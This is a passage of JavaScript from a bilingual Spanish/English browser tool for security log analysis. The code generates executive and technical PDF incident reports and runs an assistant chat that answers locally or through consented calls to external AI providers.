    P.line('1. Resumen para decisión', { size: 12, bold: true, gap: 2 });
    P.line(iaResumen || summaryNow(), { size: 9.5, gap: 4 });
    P.line('2. Qué necesita saber', { size: 12, bold: true, gap: 2 });
    execBullets().forEach(([t, d]) => { P.line(t, { size: 9, bold: true }); P.line(d, { size: 9, gap: 2 }); });
    P.line('3. Nivel de riesgo', { size: 12, bold: true, gap: 2 });
    P.line(`${tr(r.general)} · ${r.score}/100. ${riskText(r.general)}`, { size: 9.5, gap: 3 });
    const sevImg = chartPng(sevConfig());
    if (sevImg) addPdfFig(P, sevImg, 'Incidentes por gravedad');

    if (P.y > 220) P.page();
    P.line('4. Cómo ocurrió', { size: 12, bold: true, gap: 2 });
    const diagram = await attackDiagramPng(top);
    if (diagram) {
      if (P.y > 185) P.page();
      P.doc.addImage(diagram, 'JPEG', 10, P.y, 190, 42.4);
      P.y += 48;
    }
    const latDiagram = await lateralDiagramPng(top);
    if (latDiagram) {
      if (P.y > 235) P.page();
      P.doc.addImage(latDiagram, 'JPEG', 10, P.y, 190, 27.1);
      P.y += 33;
    }
    P.line(plainNarrative(top), { size: 9, gap: 3 });
    const mapImg = await mapImageForPdf(top);
    if (mapImg) {
      if (P.y > 140) P.page();
      P.doc.addImage(mapImg, 'JPEG', 10, P.y, 190, 144);
      P.doc.setFontSize(7); P.doc.setTextColor(90); P.doc.text(tr(`Mapa de ataque · ${top ? top.id : ''}`), 10, P.y + 148);
      P.y += 154;
    }

    if (P.y > 252) P.page();
    P.line('5. Qué está afectado', { size: 12, bold: true, gap: 2 });
    P.line(`${BI('Eventos', 'Events')}: ${fmtN(EVT.length)} · ${BI('Cuentas', 'Accounts')}: ${uniq(FINDINGS.flatMap((f) => f.users)).length} · ${BI('Equipos destino', 'Target hosts')}: ${uniq(FINDINGS.flatMap((f) => f.hosts)).length} · ${BI('Casos abiertos', 'Open cases')}: ${INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length}`, { size: 9, gap: 3 });
    INCIDENTS.slice(0, 5).forEach((i) => P.line(`${i.id} · ${tr(i.sev)} · ${i.title} → ${(isUiEn() ? decideEn : decide)(i).nivel}`, { size: 8.5 }));

    if (P.y > 250) P.page();
    P.line('6. Recomendaciones', { size: 12, bold: true, gap: 2 });
    const a = prioritizedActions();
    P.line('Ahora · contención', { size: 9, bold: true });
    a.now.forEach((x) => P.line('• ' + x, { size: 8.5 }));
    P.line('24–72 h · investigación', { size: 9, bold: true });
    a.next.forEach((x) => P.line('• ' + x, { size: 8.5 }));
    P.line('Prevención', { size: 9, bold: true });
    a.prevent.forEach((x) => P.line('• ' + x, { size: 8.5 }));

    if (P.y > 255) P.page();
    P.line('7. Estado del caso', { size: 12, bold: true, gap: 2 });
    const c = triageState();
    P.line(`${BI('Triage', 'Triage')}: ${ESTADOS.map((s) => `${tr(s)}: ${c[s]}`).join(' · ')} · ${BI('Pasos pendientes', 'Pending steps')}: ${pbPendientes()}`, { size: 8.5, gap: 3 });

    if (mode === 'tecnico') {
      if (P.y > 240) P.page();
      P.line('8. Detalle técnico', { size: 12, bold: true, gap: 2 });
      P.line('Metadatos y calidad', { size: 9, bold: true });
      P.line(`${BI('Archivo', 'File')}: ${srcName || 'demo'} · ${BI('Registros', 'Records')}: ${EVT.length} · ${BI('Hojas', 'Sheets')}: ${SHEETS.map((s) => `${s.name} (${s.rows})`).join(', ')}`, { size: 8 });
      P.line(`Rango: ${TIMED.length ? `${fmt(TIMED[0].ts)} → ${fmt(TIMED[TIMED.length - 1].ts)}` : 'sin fechas'} · MTTD/MTTR: ${tiempos().mttd === null ? '—' : tiempos().mttd.toFixed(1) + ' h'} / ${tiempos().mttr === null ? '—' : tiempos().mttr.toFixed(1) + ' h'}`, { size: 8 });
      P.line(`SHA-256: ${FILE_HASH || BI('no disponible', 'not available')}`, { size: 7, color: 90, gap: 3 });
      const figs = [['Top tipos de señal', topConfig()], ['Entidades con mayor riesgo', entConfig()], ['Activos más afectados', hostConfig()]];
      figs.forEach(([cap, cfg]) => { const im = chartPng(cfg); if (im) addPdfFig(P, im, cap); });
      INCIDENTS.forEach((i) => {
        if (P.y > 245) P.page();
        P.line(`${i.id} · ${i.title} [${tr(i.sev)}] · ${BI('riesgo', 'risk')} ${i.risk}/100`, { size: 11, bold: true, gap: 1 });
        fichaInterna(i).forEach(([k, v]) => P.line(`${k}: ${v}`, { size: 8.5 }));
        pdfDiagram(P, i.tactics.length ? i.tactics : ['Sin táctica asignada'], `Cadena de ataque · ${i.id}`);
        i.findings.forEach((f) => {
          P.line(`${f.id} [${tr(f.sev)}] ${fx(f).title} · MITRE ${f.mitre.join(', ') || '—'}`, { size: 8.5, bold: true });
          P.line(`${BI('Qué pasó', 'What happened')}: ${fx(f).desc}`, { size: 8 });
          P.line(`${BI('Por qué', 'Why')}: ${fx(f).justification}`, { size: 8 });
          f.evidence.slice(0, 4).forEach((e) => P.line(`- ${e.aprox ? 'sin fecha' : fmt(e.ts)} | ${e.user} | ${e.ip} | ${e.host} → ${e.dest || '—'} | ${e.detail}`, { size: 7.2 }));
        });
        P.line('Plan:', { size: 8.5, bold: true });
        planFases(i).forEach(([fase, items]) => { P.line(fase + ':', { size: 8, bold: true }); items.forEach((x) => P.line('- ' + x, { size: 7.8 })); });
        P.y += 3;
      });
    }

    if (P.y > 245) P.page();
    P.line('Anexo · indicadores y limitaciones', { size: 12, bold: true, gap: 2 });
    Object.entries(IOC).forEach(([k, v]) => P.line(`${k}: ${v.slice(0, 20).join(', ') || '—'}${v.length > 20 ? ` (+${v.length - 20})` : ''}`, { size: 7.8 }));
    P.line('Limitaciones: análisis basado en reglas y en los registros disponibles; las fechas usan la hora local del navegador; no consulta reputación externa automáticamente. No sustituye la validación de un analista.', { size: 8, gap: 2 });
    P.footer();
    doc.save(`informe_${mode}_${stamp()}.pdf`);
    toast('PDF generado', 'ok');
  } catch (err) {
    console.error(err);
    toast('No se pudo generar el PDF: ' + (err && err.message ? err.message : err), 'err', 8000);
  } finally {
    hideLoading();
  }
}

/* selector de vista */
if ($('repMode')) {
  $('repMode').value = reportMode;
  $('repMode').addEventListener('change', () => {
    reportMode = $('repMode').value === 'tecnico' ? 'tecnico' : 'ejecutivo';
    lsSet('reportMode', reportMode);
    markDirty('rep');
    if (currentTab() === 'rep') renderReport();
  });
}


/* ---------- asistente ---------- */
const SYS = `Eres analista SOC Nivel 2 y asistente de un análisis de logs. Responde en español. Usa EXCLUSIVAMENTE el contexto JSON proporcionado. No inventes hallazgos, IPs, usuarios, equipos ni eventos. Distingue entre hechos (presentes en la evidencia) e hipótesis (marcadas como tales). Si la evidencia no basta, dilo explícitamente y sugiere qué registros pedir. Sé conciso y accionable.`;
const AI_PROVIDERS = {
  local: { label: 'Local (sin IA externa)', short: 'Local', needsKey: false, kind: 'local', models: [], note: 'Modo local: respuestas deterministas sin enviar datos. Elige un proveedor para preguntas libres.' },
  anthropic: { label: 'Anthropic Claude', short: 'Claude', needsKey: true, kind: 'anthropic', endpoint: 'https://api.anthropic.com/v1/messages', placeholder: 'sk-ant-…', models: ['claude-sonnet-5-5', 'claude-opus-5-5', 'claude-fable-5-1', 'claude-haiku-5-5'] },
  openai: { label: 'OpenAI', short: 'OpenAI', needsKey: true, kind: 'openai', endpoint: 'https://api.openai.com/v1/chat/completions', placeholder: 'sk-…', models: ['gpt-6.1-terra', 'gpt-6.1-sol', 'gpt-6.1-terra-pro', 'gpt-6.1-sol-pro'] },
  gemini: { label: 'Google Gemini', short: 'Gemini', needsKey: true, kind: 'gemini', placeholder: 'AIza…', models: ['gemini-3.8-flash', 'gemini-4-argon', 'gemini-3.6-flash', 'gemini-3.5-flash-lite'] },
  deepseek: { label: 'DeepSeek', short: 'DeepSeek', needsKey: true, kind: 'openai', endpoint: 'https://api.deepseek.com/chat/completions', placeholder: 'sk-…', models: ['deepseek-flash', 'deepseek-v4-pro'] },
  mistral: { label: 'Mistral AI', short: 'Mistral', needsKey: true, kind: 'openai', endpoint: 'https://api.mistral.ai/v1/chat/completions', placeholder: 'clave de Mistral', models: ['mistral-large-4', 'mistral-medium-3-5', 'mistral-small-2603'] },
  openrouter: { label: 'OpenRouter', short: 'OpenRouter', needsKey: true, kind: 'openai', endpoint: 'https://openrouter.ai/api/v1/chat/completions', placeholder: 'sk-or-…', models: ['openai/gpt-6.1-terra', 'openai/gpt-6.1-sol', 'anthropic/claude-sonnet-5.5', 'google/gemini-4-argon', 'deepseek/deepseek-v4.1-flash-1017', 'mistralai/mistral-large-4-0'] },
  ollama: { label: 'Ollama local', short: 'Ollama', needsKey: false, kind: 'openai', endpoint: 'http://localhost:11434/v1/chat/completions', placeholder: 'No requiere key', models: ['gemma4', 'qwen3.5', 'qwen3', 'gpt-oss', 'deepseek-r1', 'llama3.1'] }
};
function aiInfo() { return AI_PROVIDERS[aiProvider] || AI_PROVIDERS.local; }
function applyAIProvider(id, initial = false) {
  id = AI_PROVIDERS[id] ? id : 'local';
  if (!aiModels || typeof aiModels !== 'object') aiModels = {};
  if (!aiKeys || typeof aiKeys !== 'object') aiKeys = {};
  const prev = aiProvider;
  if (!initial) { aiKeys[aiProvider] = aiKey; if ($('aiModel') && $('aiModel').value) aiModels[aiProvider] = $('aiModel').value; }
  aiProvider = id;
  if (!initial && prev !== id && $('aiConsent')) $('aiConsent').checked = false;
  aiKey = aiKeys[id] || '';
  const p = aiInfo();
  const ps = $('aiProvider'); if (ps) ps.value = id;
  const ms = $('aiModel');
  if (ms) {
    ms.innerHTML = p.models.length ? p.models.map((m) => `<option value="${esc(m)}">${esc(m)}</option>`).join('') : '<option value="">— modo local —</option>';
    const saved = aiModels[id];
    ms.value = p.models.includes(saved) ? saved : (p.models[0] || '');
    ms.disabled = !p.models.length;
  }
  const key = $('apikey');
  if (key) {
    key.value = aiKey;
    key.disabled = !p.needsKey;
    key.placeholder = p.needsKey ? (p.placeholder || 'API key') : (p.kind === 'openai' ? 'No requiere key' : 'No se usa en modo local');
  }
  const kl = $('aiKeyLabel'); if (kl) kl.textContent = p.needsKey ? `API key · ${p.label}` : 'API key';
  const ct = $('aiConsentText'); if (ct) ct.textContent = p.label;
  const note = $('aiProviderNote');
  if (note) note.textContent = (p.note || (p.needsKey
    ? `Se enviará un fragmento del análisis a ${p.label} usando tu clave desde el navegador. Algunos proveedores pueden bloquear CORS; si falla, prueba OpenRouter o un proxy.`
    : 'Ollama se ejecuta en tu equipo (localhost:11434) y no requiere clave; necesita CORS habilitado.')) + ' Modelos actualizados a octubre de 2026.';
  const clear = $('aiClear'); if (clear) clear.disabled = !p.needsKey;
  lsSet('aiProvider', id); lsSet('aiModels', aiModels);
  updateAiChars();
}
function aiHeaders(p, extra = {}) {
  const h = { 'content-type': 'application/json', ...extra };
  if (p.needsKey && aiKey) h.Authorization = 'Bearer ' + aiKey;
  if (aiProvider === 'openrouter') { h['HTTP-Referer'] = 'https://soc-lens.local'; h['X-Title'] = 'SOC Lens'; }
  return h;
}
const SYS_EN = `You are a Level 2 SOC analyst and the assistant for a log analysis. Respond in English. Use EXCLUSIVELY the JSON context provided. Do not invent findings, IPs, users, hosts or events. Separate facts (present in the evidence) from hypotheses (label them as such). When the evidence is not enough, say so explicitly and suggest which records to request. Be concise and actionable.`;
const sysPrompt = () => (window.isUiEn && window.isUiEn() ? SYS_EN : SYS);
const ackIA = () => (window.isUiEn && window.isUiEn() ? 'Understood. I will use only that context.' : 'Entendido. Usaré únicamente ese contexto.');

async function callAI(text) {
  const p = aiInfo();
  if (p.kind === 'local') throw new Error('El modo local no usa proveedor externo.');
  const model = ($('aiModel') && $('aiModel').value) || p.models[0];
  const ctx = contextoIA();
  const history = chatMsgs.slice(-8);
  let r;
  if (p.kind === 'anthropic') {
    r = await fetch(p.endpoint, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-api-key': aiKey, 'anthropic-version': '2023-06-01', 'anthropic-dangerous-direct-browser-access': 'true' },
      body: JSON.stringify({ model, max_tokens: 900, system: sysPrompt(), messages: [{ role: 'user', content: `CONTEXTO DEL CASO (JSON):\n${ctx}` }, { role: 'assistant', content: ackIA() }, ...history] })
    });
  } else if (p.kind === 'gemini') {
    const contents = [
      { role: 'user', parts: [{ text: `CONTEXTO DEL CASO (JSON):\n${ctx}` }] },
      { role: 'model', parts: [{ text: ackIA() }] },
      ...history.map((m) => ({ role: m.role === 'assistant' ? 'model' : 'user', parts: [{ text: m.content }] }))
    ];
    r = await fetch(`https://generativelanguage.googleapis.com/v1beta/models/${encodeURIComponent(model)}:generateContent`, {
      method: 'POST', headers: { 'content-type': 'application/json', 'x-goog-api-key': aiKey },
      body: JSON.stringify({ systemInstruction: { parts: [{ text: sysPrompt() }] }, contents, generationConfig: { maxOutputTokens: 900, temperature: 0.2 } })
    });
  } else {
    const reasoning = aiProvider === 'openai' && /^(o\d|gpt-6)/i.test(model);
    const body = { model, messages: [{ role: 'system', content: sysPrompt() }, { role: 'user', content: `CONTEXTO DEL CASO (JSON):\n${ctx}` }, { role: 'assistant', content: ackIA() }, ...history], ...(reasoning ? { max_completion_tokens: 900 } : { max_tokens: 900, temperature: 0.2 }) };
    r = await fetch(p.endpoint, { method: 'POST', headers: aiHeaders(p), body: JSON.stringify(body) });
  }
  if (!r.ok) {
    let detail = '';
    try { const j = await r.json(); detail = (j.error && (j.error.message || j.error)) || j.message || ''; } catch (_) {}
    let msg;
    if (r.status === 401 || r.status === 403) msg = `API key inválida o sin permisos para ${p.label}.`;
    else if (r.status === 429) msg = `Límite de uso de ${p.label} alcanzado; espera un momento.`;
    else if (r.status === 0 || r.status === 404) msg = `No se pudo conectar con ${p.label} (CORS, URL o modelo). ${detail}`;
    else msg = `Error ${r.status} de ${p.label}. ${detail}`;
    const e = new Error(msg); e.status = r.status; throw e;
  }
  const j = await r.json();
  let answer = '';
  if (p.kind === 'anthropic') answer = (j.content || []).map((c) => c.text || '').join('');
  else if (p.kind === 'gemini') answer = (j.candidates?.[0]?.content?.parts || []).map((c) => c.text || '').join('');
  else answer = j.choices?.[0]?.message?.content || j.choices?.[0]?.text || '';
  answer = String(answer).trim();
  if (!answer) throw new Error(`${p.label} no devolvió contenido. Revisa el modelo o la clave.`);
  return answer;
}
async function askAI(text) {
  text = String(text || '').trim();
  if (!text) return;
  if (!analyzed) { toast('Primero carga un archivo o usa la demo.', 'warn'); return; }
  addMsg('user', text);
  const p = aiInfo();
  if (p.kind === 'local') {
    setTimeout(() => addMsg('a', localAnswer(text), BI('Local · sin envío', 'Local · no data sent')), 180);
    return;
  }
  if (!$('aiConsent').checked) {
    addMsg('a', BI(`Para usar ${p.label}, marca la casilla de consentimiento y pulsa Enviar de nuevo. Mientras tanto puedes usar el proveedor «Local».`, `To use ${p.label}, tick the consent box and press Send again. Meanwhile you can use the «Local» provider.`), BI('Aviso', 'Notice'));
    return;
  }
  if (p.needsKey && !aiKey) {
    addMsg('a', BI(`Pega tu API key de ${p.label} arriba o cambia a «Local (sin IA externa)».`, `Paste your ${p.label} API key above or switch to «Local (no external AI)».`), BI('Aviso', 'Notice'));
    return;
  }
  addMsg('a', BI(`Analizando con ${p.label}…`, `Analyzing with ${p.label}…`), p.short);
  const thinking = $('chat').lastElementChild;
  try {
    chatMsgs.push({ role: 'user', content: text });
    const answer = await callAI(text);
    if (thinking) thinking.remove();
    chatMsgs.push({ role: 'assistant', content: answer });
    addMsg('a', answer, p.short);
  } catch (err) {
    if (thinking) thinking.remove();
    addMsg('a', 'No se pudo completar la consulta: ' + (err.message || err), `${p.short} · error`);
  }
}
function updateAiChars() {
  if (!$('aiChars')) return;
  const p = aiInfo();
  const ready = p.kind !== 'local' && $('aiConsent').checked && (!p.needsKey || !!aiKey);
  if (!analyzed) { $('aiChars').textContent = 'Carga datos para calcular el contexto.'; }
  else {
    const n = contextoIA().length;
    $('aiChars').textContent = ready
      ? `Contexto a enviar a ${p.label}: ${fmtN(n)} caracteres (~${fmtN(Math.round(n / 4))} tokens).`
      : `Modo local: no se envía nada. ${p.kind !== 'local' && p.needsKey && !aiKey ? `Falta la key de ${p.label}.` : ''}`;
  }
  if ($('aiBadge')) $('aiBadge').textContent = ready ? p.short : (p.kind === 'local' ? 'Local' : (p.needsKey && !aiKey ? 'Sin key' : 'Local'));
}
function contextoIA() {
  const r = generalRisk(), q = calidad(), t = tiempos();
  return JSON.stringify({
    meta: { fuente: srcName, filas: EVT.length, hojas: SHEETS.map((s) => s.name), rango: q.range ? { desde: fmt(q.range.from), hasta: fmt(q.range.to) } : null, sha256: FILE_HASH },
    configuracion: CFG,
    calidad: { columnas_faltantes: q.faltan, filas_sin_fecha: q.sinFecha, filas_sin_usuario_ip: q.sinUsuarioIp, excluidos_allowlist: q.ignorados, mttd_horas: t.mttd, mttr_horas: t.mttr },
    resumen: resumenBase(),
    riesgo: { nivel: r.general, puntaje: r.score, conteo: r.c },
    incidentes: INCIDENTS.slice(0, 12).map((i) => ({ id: i.id, titulo: i.title, severidad: i.sev, riesgo: i.risk, estado: estadoInc(i), narrativa: narrativa(i), usuarios: i.users.slice(0, 12), ips: i.ips.slice(0, 12), equipos: i.hosts.slice(0, 12), cadena: i.tactics, decision: decide(i), hallazgos: i.findings.map((f) => f.id) })),
    hallazgos: FINDINGS.slice(0, 45).map((f) => ({ id: f.id, severidad: f.sev, categoria: f.cat, mitre: f.mitre, titulo: f.title, descripcion: f.desc, justificacion: f.justification, accion: f.accion, evidencias: f.evidenceTotal, muestra: f.evidence.slice(0, 5).map((e) => ({ fecha: e.aprox ? null : fmt(e.ts), usuario: e.user, ip: e.ip, origen: e.host, destino: e.dest, detalle: e.detail })), estado: estadoFinding(f.key) })),
    ioc: Object.fromEntries(Object.entries(IOC).map(([k, v]) => [k, v.slice(0, 30)])),
    triage: ESTADOS.map((s) => [s, FINDINGS.filter((f) => estadoFinding(f.key) === s).length])
  });
}
/* Respuestas del asistente local en inglés (misma lógica que localAnswer, sin llamar a ningún proveedor). */
function localAnswerEn(text) {
  const sevName = (x) => (I18N.en.sevs[x] || x);
  if (!analyzed) return 'There is no analyzed data yet. Load a file or use the demo and I can answer from the findings.';
  const q = low(text);
  const top = INCIDENTS.slice(0, 3);
  if (/falso|falsos|false|fp\b/.test(q)) {
    const cand = FINDINGS.filter((f) => !f.exito && (f.sev === 'Bajo' || f.sev === 'Medio' || f.evidenceTotal <= 2)).slice(0, 6);
    if (!cand.length) return 'No low-evidence findings stand out. Still, always validate service accounts and scheduled processes before closing a finding as a false positive.';
    return 'Candidates to review as possible false positives (not confirmed):\n\n' + cand.map((f) => `• ${f.id} [${sevName(f.sev)}] ${findingEn(f).title}\n  Validate: ${(PLAN_EN[f.cat] || {}).i || 'review the evidence and the asset context.'}`).join('\n\n') + '\n\nNone is closed automatically: confirm with the asset owner and document the decision.';
  }
  if (/evidencia|evidence|falta|missing|lack|request|faltante|pedir/.test(q)) {
    const qq = calidad();
    const puntos = [];
    if (qq.faltan.length) puntos.push(`Key columns are missing: ${qq.faltan.join(', ')}.`);
    if (qq.sinFecha) puntos.push(`${fmtN(qq.sinFecha)} row(s) have no valid date; time-based detections skip them.`);
    if (!TIMED.length) puntos.push('There are no events with a usable date.');
    if (!EVT.some((e) => e.tdet)) puntos.push('There is no detection-date column: real MTTD cannot be calculated.');
    if (!EVT.some((e) => e.tres)) puntos.push('There is no response/closure column: MTTE/MTTR cannot be calculated.');
    if (!EVT.some((e) => e.proc)) puntos.push('There is no process/command-line field: command-based detections are lost.');
    if (!puntos.length) puntos.push('The key columns are present. To close the case, you still need business context: asset owner, change ticket and confirmation from the user.');
    return 'Missing evidence or file limits:\n\n' + puntos.map((p) => '• ' + p).join('\n') + '\n\nSuggestion: export a wider range (±24 h), include the parent process and the host logs for the same window.';
  }
  if (/contener|contain|primero|first|prior|acción|accion|action/.test(q)) {
    if (!top.length) return 'There are no incidents to contain with the current rules.';
    return 'Suggested containment order:\n\n' + top.map((i, n) => `${n + 1}. ${i.id} [${sevName(i.sev)}] ${incidentTitleEn(i)}\n   ${decideEn(i).nivel}: ${decideEn(i).accion}`).join('\n\n') + '\n\nStart with the highest-severity incident and confirm its scope before changing anything.';
  }
  if (/ioc|indicador|indicator/.test(q)) {
    return 'Indicators extracted from events with findings:\n\n' + Object.entries(IOC).map(([k, v]) => `• ${IOC_EN[k] || k}: ${v.length ? v.slice(0, 8).join(', ') + (v.length > 8 ? ` (+${v.length - 8})` : '') : '—'}`).join('\n');
  }
  if (/mitre|t[aá]ctica|t[eé]cnica|tactic|technique/.test(q)) {
    const tac = {};
    FINDINGS.forEach((f) => { tac[f.tactic] = (tac[f.tactic] || 0) + 1; });
    return 'Observed MITRE coverage:\n\n' + Object.entries(tac).sort((a, b) => b[1] - a[1]).map(([k, n]) => `• ${k}: ${n} finding(s)`).join('\n') + `\n\nChain of the main incident: ${top[0] ? top[0].tactics.join(' → ') : '—'}`;
  }
  const idm = text.match(/H-\d{2,}/i);
  if (idm) {
    const f = FINDINGS.find((x) => x.id.toLowerCase() === idm[0].toLowerCase());
    if (f) {
      const x = findingEn(f);
      return `${f.id} · ${x.title} [${sevName(f.sev)}]\n\nWhat happened: ${x.desc}\n\nWhy: ${x.justification}\n\nRemediation: ${x.accion}\n\nMITRE: ${f.mitre.join(', ') || '—'} · Evidence: ${f.evidenceTotal}.\n\nInitial evidence:\n` + f.evidence.slice(0, 4).map((e) => `• ${e.aprox ? 'no date' : fmt(e.ts)} | ${e.user} | ${e.ip} | ${e.host} → ${e.dest || '—'} | ${trC(e.detail)}`).join('\n');
    }
  }
  const r = generalRisk();
  return `${execSummaryTextEn()}\n\nOverall risk: ${sevName(r.general)} (${r.score}/100).\n\n` + (top.length ? 'Priority incidents:\n' + top.map((i) => `• ${i.id} [${sevName(i.sev)}] ${incidentTitleEn(i)} — ${decideEn(i).nivel}`).join('\n') : 'No incidents were formed.') + '\n\nI can answer about the executive summary, containment, false positives, missing evidence, IoCs, MITRE, or a specific finding (for example H-03).';
}

function localAnswer(text) {
  if (window.isUiEn && window.isUiEn()) return localAnswerEn(text);
  if (!analyzed) return 'Todavía no hay datos analizados. Carga un archivo o usa la demo y podré responder con base en los hallazgos.';
  const q = low(text);
  const top = INCIDENTS.slice(0, 3);
  if (/falso|falsos|fp\b/.test(q)) {
    const cand = FINDINGS.filter((f) => !f.exito && (f.sev === 'Bajo' || f.sev === 'Medio' || f.evidenceTotal <= 2)).slice(0, 6);
    if (!cand.length) return 'No hay hallazgos de baja evidencia evidentes. Aun así, valida siempre las cuentas de servicio y los procesos programados antes de cerrar como falso positivo.';
    return 'Candidatos a revisar como posible falso positivo (no confirmados):\n\n' + cand.map((f) => `• ${f.id} [${f.sev}] ${f.title}\n  Validar: ${(PLAN[f.cat] || {}).i || 'revisar la evidencia y el contexto del activo.'}`).join('\n\n') + '\n\nNinguno se cierra automáticamente: confirma con el propietario del activo y documenta el motivo.';
  }
  if (/evidencia|falta|faltante|pedir/.test(q)) {
    const qq = calidad();
    const puntos = [];
    if (qq.faltan.length) puntos.push(`Faltan columnas clave: ${qq.faltan.join(', ')}.`);
    if (qq.sinFecha) puntos.push(`${fmtN(qq.sinFecha)} fila(s) no tienen fecha válida; las detecciones temporales las omiten.`);
    if (!TIMED.length) puntos.push('No hay eventos con fecha utilizable.');
    if (!EVT.some((e) => e.tdet)) puntos.push('No hay columna de fecha de detección: no se puede calcular MTTD real.');
    if (!EVT.some((e) => e.tres)) puntos.push('No hay columna de respuesta/cierre: no se puede calcular MTTE/MTTR.');
    if (!EVT.some((e) => e.proc)) puntos.push('No hay línea de proceso/comando: las detecciones de comandos se pierden.');
    if (!puntos.length) puntos.push('Las columnas clave están presentes. Para cerrar el caso faltaría contexto del negocio: propietario del activo, ticket de cambio y validación con el usuario.');
    return 'Evidencia faltante o límites del archivo:\n\n' + puntos.map((p) => '• ' + p).join('\n') + '\n\nSugerencia: exporta un rango más amplio (±24 h), incluye el proceso padre y los logs del EDR si están disponibles.';
  }
  if (/contener|primero|prior|acción|accion/.test(q)) {
    if (!top.length) return 'No hay incidentes que contener con las reglas actuales.';
    return 'Orden sugerido de contención:\n\n' + top.map((i, n) => `${n + 1}. ${i.id} [${i.sev}] ${i.title}\n   ${decide(i).nivel}: ${decide(i).accion}`).join('\n\n') + '\n\nEmpieza por el de mayor severidad con acceso exitoso y mayor exposición externa.';
  }
  if (/ioc|indicador/.test(q)) {
    return 'Indicadores extraídos de eventos con hallazgo:\n\n' + Object.entries(IOC).map(([k, v]) => `• ${k}: ${v.length ? v.slice(0, 8).join(', ') + (v.length > 8 ? ` (+${v.length - 8})` : '') : '—'}`).join('\n');
  }
  if (/mitre|t[aá]ctica|t[eé]cnica/.test(q)) {
    const tac = {};
    FINDINGS.forEach((f) => { tac[f.tactic] = (tac[f.tactic] || 0) + 1; });
    return 'Cobertura MITRE observada:\n\n' + Object.entries(tac).sort((a, b) => b[1] - a[1]).map(([k, n]) => `• ${k}: ${n} hallazgo(s)`).join('\n') + `\n\nCadena del incidente principal: ${top[0] ? top[0].tactics.join(' → ') : '—'}.`;
  }
  const idm = text.match(/H-\d{2,}/i);
  if (idm) {
    const f = FINDINGS.find((x) => x.id.toLowerCase() === idm[0].toLowerCase());
    if (f) return `${f.id} · ${f.title} [${f.sev}]\n\nQué pasó: ${f.desc}\n\nPor qué: ${f.justification}\n\nRemediación: ${f.accion}\n\nMITRE: ${f.mitre.join(', ') || '—'} · Evidencias: ${f.evidenceTotal}.\n\nEvidencia inicial:\n` + f.evidence.slice(0, 4).map((e) => `• ${e.aprox ? 'sin fecha' : fmt(e.ts)} | ${e.user} | ${e.ip} | ${e.host} → ${e.dest || '—'} | ${e.detail}`).join('\n');
  }
  const r = generalRisk();
  return `${resumenBase()}\n\nRiesgo general: ${r.general} (${r.score}/100).\n\n` + (top.length ? 'Incidentes prioritarios:\n' + top.map((i) => `• ${i.id} [${i.sev}] ${i.title} — ${decide(i).nivel}`).join('\n') : 'Sin incidentes formados.') + '\n\nPuedo responder por resumen ejecutivo, contención, falsos positivos, evidencia faltante, IoC, MITRE o un hallazgo concreto (por ejemplo H-03).';
}
function addMsg(role, text, tag) {
  const d = document.createElement('div');
  d.className = 'msg ' + (role === 'user' ? 'u' : 'a');
  const t = document.createElement('span'); t.className = 'tag'; t.textContent = tag || (role === 'user' ? BI('Tú', 'You') : BI('Asistente', 'Assistant'));
  const body = document.createElement('span'); body.textContent = text;
  d.appendChild(t); d.appendChild(body);
  $('chat').appendChild(d); $('chat').scrollTop = 1e9;
}
/* ---------- ajustes: calidad, mapeo, configuración ---------- */
function renderCalidad() {
  if (!analyzed) { $('calidad').innerHTML = 'Carga un archivo para ver el resumen de calidad.'; return; }
  const q = calidad(), t = tiempos();
  const fmtT = (h) => h === null ? null : (h < 1 ? Math.round(h * 60) + ' min' : h.toFixed(1) + ' h');
  $('calidad').innerHTML = `
    <div class="kv">
      <dt>Archivo</dt><dd>${esc(srcName || 'demo')} · ${fmtBytes(FILE_SIZE)}</dd>
      <dt>Hojas procesadas</dt><dd>${esc(SHEETS.map((s) => `${s.name} (${fmtN(s.rows)} filas, encabezado en fila ${s.headerRow})`).join(' · ') || '—')}</dd>
      <dt>Registros</dt><dd>${fmtN(q.total)} · ${fmtN(q.flagged)} evento(s) con hallazgo · ${fmtN(q.ignorados)} excluido(s)</dd>
      <dt>Rango temporal</dt><dd>${q.range ? `${fmt(q.range.from)} → ${fmt(q.range.to)}` : 'sin fechas válidas'}</dd>
      <dt>Calidad</dt><dd>${q.faltan.length ? `<span data-style="color:#fbbf24">Faltan columnas: ${esc(q.faltan.join(', '))}</span>` : '<span data-style="color:#4ade80">Todas las columnas clave presentes</span>'} · ${fmtN(q.sinFecha)} sin fecha · ${fmtN(q.sinUsuarioIp)} sin usuario/IP · ${fmtN(q.vacias)} vacías</dd>
      <dt>MTTD / MTTR</dt><dd>${fmtT(t.mttd) || 'no disponible'} / ${fmtT(t.mttr) || 'no disponible'}</dd>
      <dt>Hash SHA-256</dt><dd><code data-style="word-break:break-all;font-size:11px">${esc(FILE_HASH || '—')}</code></dd>
    </div>
    <p class="muted" data-style="margin-top:10px">Los eventos sin fecha válida se excluyen de las detecciones que dependen del tiempo (fuerza bruta, lateralidad, anomalías) pero se conservan en el explorador y en los patrones de comandos.</p>`;
}
function renderMapping() {
  if (!RAW.length) { $('mapping').innerHTML = '<p class="muted">Carga un archivo para asignar columnas.</p>'; $('mapNote').textContent = ''; return; }
  $('mapping').innerHTML = Object.entries(FIELDS).map(([k, f]) => {
    const st = fieldStats(map[k], 1200);
    return `<label class="field" data-map-wrap="${k}"><span>${esc(f.label)}</span>
      <select data-map="${k}"><option value="">— no disponible —</option>${HEADERS.map((h) => `<option value="${esc(h)}" ${h === map[k] ? 'selected' : ''}>${esc(h)}</option>`).join('')}</select>
      <small>${map[k] ? `${st.fill}% ${isUiEn() ? 'with data · e.g.' : 'con datos · ej.'} ${esc(st.sample || '—')}` : (isUiEn() ? 'Not assigned' : 'No asignada')}</small></label>`;
  }).join('');
  $('mapNote').textContent = `${HEADERS.length} columna(s) detectada(s) en el archivo.`;
}
function parseAllow(v) { return uniq(String(v || '').split(/\r?\n/).map((s) => s.trim()).filter(Boolean)); }
function renderAllow() {
  if (!$('allowUsers')) return;
  if ($('critHosts')) { $('critHosts').value = ACTIVOS.hosts.join('\n'); $('privUsers').value = ACTIVOS.users.join('\n'); }
  $('allowUsers').value = (ALLOW.users || []).join('\n');
  $('allowIps').value = (ALLOW.ips || []).join('\n');
  $('allowHosts').value = (ALLOW.hosts || []).join('\n');
  const q = analyzed ? calidad() : null;
  $('allowNote').textContent = q ? `${fmtN(q.ignorados)} evento(s) excluido(s) actualmente.` : 'Aún sin datos.';
}
function renderStorage() {
